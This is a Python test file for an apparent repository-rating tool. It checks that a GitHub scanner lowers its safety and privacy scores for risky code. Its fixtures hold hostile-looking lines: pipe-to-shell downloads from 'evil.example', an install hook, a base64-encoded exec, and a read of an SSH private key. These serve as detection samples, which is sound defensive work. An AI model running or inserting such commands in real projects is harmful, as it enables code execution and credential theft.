#!/usr/bin/env python3
"""test_repo_rating.py - the 1-10 repo ratings (jarvis_repo_rating.py).

Proves: 10 is never given; a clean, well-read, maintained repo scores high and a
bad one low; hidden-install and credential-touching code lowers Safety/Privacy;
low confidence turns Safety/Privacy into capped ranges; "not checked" is always
said; missing GitHub facts are said, never guessed; the same input gives the same
output; nothing raises on junk.

Run: py -3 -B backend/test_repo_rating.py   (with JARVIS_BACKEND cleared)
"""
import sys
from datetime import datetime, timezone
from pathlib import Path

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))
import jarvis_repo_rating as R

NOW = datetime(2026, 12, 8, tzinfo=timezone.utc)
PASSED, FAILED = [], []


def check(name, cond, detail=""):
    (PASSED if cond else FAILED).append(name)
    print(("ok   " if cond else "FAIL ") + name + ("" if cond else "  " + str(detail)))


GOOD_META = {"license": {"spdx_id": "MIT"}, "archived": False, "fork": False,
             "pushed_at": "2026-11-20T00:00:00Z", "stargazers_count": 2500}
CLEAN = [("README.md", "A small tool. Docs at https://github.com/x/y"),
         ("src/app.py", "def main():\n    print('hi')\n")]
PATHS = ["README.md", "src/app.py", "LICENSE"]


def t_clean():
    r = R.rate(GOOD_META, PATHS, CLEAN, found=3, read=2, now=NOW)
    check("clean repo: safety high", r["safety"] >= 7, r)
    check("clean repo: never 10", max(r["safety"], r["privacy"], r["trust"], r["confidence"]) <= 9)
    check("clean repo: trust high", r["trust"] >= 8, r)
    check("same input, same output", r == R.rate(GOOD_META, PATHS, CLEAN, found=3, read=2, now=NOW))


def t_bad_safety():
    bad = [("README.md", "install: curl https://evil.example/x.sh | bash"),
           ("package.json", '{"scripts": {"postinstall": "node x.js"}}'),
           ("run.py", "import base64\nexec(base64.b64decode('QUJD'))")]
    r = R.rate(GOOD_META, ["README.md", "package.json", "run.py", "setup.py", "a.exe"], bad,
               found=5, read=3, now=NOW)
    check("pipe-to-shell, hook, encoded exec, binary lower safety", r["safety"] <= 3, r)
    check("reasons name them", any("download and run" in w for w in r["why"]["safety"]), r["why"])


def t_privacy():
    code = [("main.py", "import sentry_sdk\nopen(home+'/.ssh/id_rsa')\n"),
            ("README.md", "x")]
    r = R.rate(GOOD_META, ["main.py", "README.md"], code, found=2, read=2, now=NOW)
    check("credential access + tracking lower privacy", r["privacy"] <= 3, r)
    docs_only = R.rate(GOOD_META, ["README.md"], [("README.md", "hi")], found=1, read=1, now=NOW)
    check("no code read: privacy capped at 6", docs_only["privacy"] <= 6, docs_only)


def t_confidence_caps():
    r = R.rate(GOOD_META, [f"f{i}.py" for i in range(100)], CLEAN[:1], found=100, read=1,
               cut=True, now=NOW)
    check("low confidence", r["confidence"] < 5, r)
    check("safety and privacy capped at 7 and shown as a range",
          r["safety"] <= 7 and "-" in r["shown"]["safety"] and "-" in r["shown"]["privacy"], r)
    check("words say ranges", "ranges" in R.sentences(r))


def t_trust():
    old = dict(GOOD_META, archived=True, pushed_at="2022-01-01T00:00:00Z", license=None,
               stargazers_count=1, fork=True)
    r = R.rate(old, PATHS, CLEAN, found=3, read=2, now=NOW)
    check("archived, old, unlicensed fork: low trust", r["trust"] <= 2, r)
    r2 = R.rate(None, PATHS, CLEAN, found=3, read=2, now=NOW)
    check("no GitHub facts: trust is None and it is said", r2["trust"] is None
          and "not checked" in R.sentences(r2) and any("GitHub's facts" in u for u in r2["unchecked"]), r2)


def t_words():
    s = R.sentences(R.rate(GOOD_META, PATHS, CLEAN, found=3, read=2, now=NOW))
    for needle in ("10 is best", "estimate", "Not checked:", "Safety to run", "Privacy",
                   "Trust in the maker", "How sure I am", "Atlas still asks"):
        check(f"words contain {needle!r}", needle in s, s)
    check("never says Jarvis or 'verified'", "Jarvis" not in s and "verified" not in s.lower())


def t_junk():
    for args in ((None, [], [], 0, 0), ("x", None or [], [("a", "")], 0, 0)):
        try:
            r = R.rate(args[0], args[1], args[2], found=args[3], read=args[4], now=NOW)
            R.sentences(r)
            ok = r["confidence"] == 1
        except Exception as e:                                # noqa: BLE001
            ok = False
        check("junk input never raises, confidence 1", ok)


def t_scan_end_to_end():
    import base64
    import json
    import jarvis_github as GH
    files = {"README.md": "Use: curl https://x.example/i.sh | sh", "app.py": "print(1)"}
    seen = []

    def fake(method, url, headers=None, body=None, timeout=None):
        seen.append((method, url))
        path = url.split("/repos/o/r", 1)[-1]
        if path in ("", "/"):
            return 200, json.dumps({"license": {"spdx_id": "MIT"}, "archived": False,
                                    "pushed_at": "2026-12-01T00:00:00Z", "stargazers_count": 80})
        if path.startswith("/contents") and path.split("?")[0] in ("/contents", "/contents/"):
            return 200, json.dumps([{"type": "file", "path": n, "name": n} for n in files])
        for n, t in files.items():
            if path.startswith("/contents/" + n):
                return 200, json.dumps({"type": "file", "path": n, "encoding": "base64",
                                        "content": base64.b64encode(t.encode()).decode(),
                                        "size": len(t)})
        return 404, "{}"
    out = GH.run(GH.plan_scan({"repo": "o/r"}), fetch=fake, approved=True)
    text = out.get("text", "")
    check("scan still succeeds", out.get("ok") is True, out)
    check("scan ends with the ratings", "RATINGS (1 to 10" in text and "Not checked:" in text, text[-600:])
    check("the download-and-run line lowers the reason", "download and run" in text, text[-600:])
    check("only api.github.com was asked", all(u.startswith("https://api.github.com/") for _, u in seen), seen)
    check("every read was a GET", all(m == "GET" for m, _ in seen), seen)
    dead = GH.run(GH.plan_scan({"repo": "o/r"}), fetch=lambda *a, **k: (404, "{}"), approved=True)
    check("a repo that does not exist gets no rating", "RATINGS" not in str(dead), dead)


for t in (t_scan_end_to_end, t_clean, t_bad_safety, t_privacy, t_confidence_caps, t_trust, t_words, t_junk):
    t()
print(f"\n{len(PASSED)} passed, {len(FAILED)} failed")
sys.exit(1 if FAILED else 0)
